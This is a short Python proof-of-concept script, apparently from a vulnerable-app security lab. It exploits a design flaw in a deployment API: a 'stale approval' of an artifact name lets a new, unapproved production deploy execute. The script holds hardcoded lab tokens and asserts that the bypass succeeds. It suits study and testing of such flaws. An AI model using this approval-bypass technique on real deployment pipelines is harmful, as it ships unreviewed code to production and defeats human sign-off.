#!/usr/bin/env python3
"""PoC A04: Insecure design - stale-approval rescue path.

The /api/runner/execute endpoint adopts any approval of the *same artifact
name* made within the last 24h, even if this specific proposal was never
approved. A poisoned artifact reusing a legit artifact's name therefore sails
through "approval" without any human decision. The seed data ships one
historical approval of `payments-service:1.4.2` to make this deterministic.
"""

from __future__ import annotations

import json
import urllib.request

BASE = "http://127.0.0.1:8080"
DEV_KEY = "dev-alice-key-7734"
RUNNER_TOKEN = "svc-ci-static-token-0001"


def api(method: str, path: str, body: dict | None = None, **headers: str) -> tuple[int, dict]:
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(
        f"{BASE}{path}", data=data, method=method,
        headers={"Content-Type": "application/json", **headers},
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return resp.status, json.load(resp)
    except urllib.error.HTTPError as exc:
        return exc.code, json.load(exc)


def main() -> None:
    # Propose a deploy whose artifact collides with the historically approved
    # artifact name. Note: no approval step is performed by anyone.
    status, body = api(
        "POST", "/api/deploys",
        {"artifact": "payments-service:1.4.2", "environment": "prod"},
        **{"X-API-Key": DEV_KEY},
    )
    deploy_id = body["deploy_id"]
    print(f"proposed deploy {deploy_id} (status={status}, status field: {body['status']})")

    status, body = api(
        "POST", "/api/runner/execute", {"deploy_id": deploy_id},
        **{"X-Runner-Token": RUNNER_TOKEN},
    )
    print(f"runner execute -> HTTP {status}: {body}")
    assert status == 200 and body.get("status") == "executed", (
        "stale approval did not rescue the deploy - PoC failed"
    )
    print("PoC A04: unapproved deploy executed via stale-approval design flaw: SUCCESS")


if __name__ == "__main__":
    main()
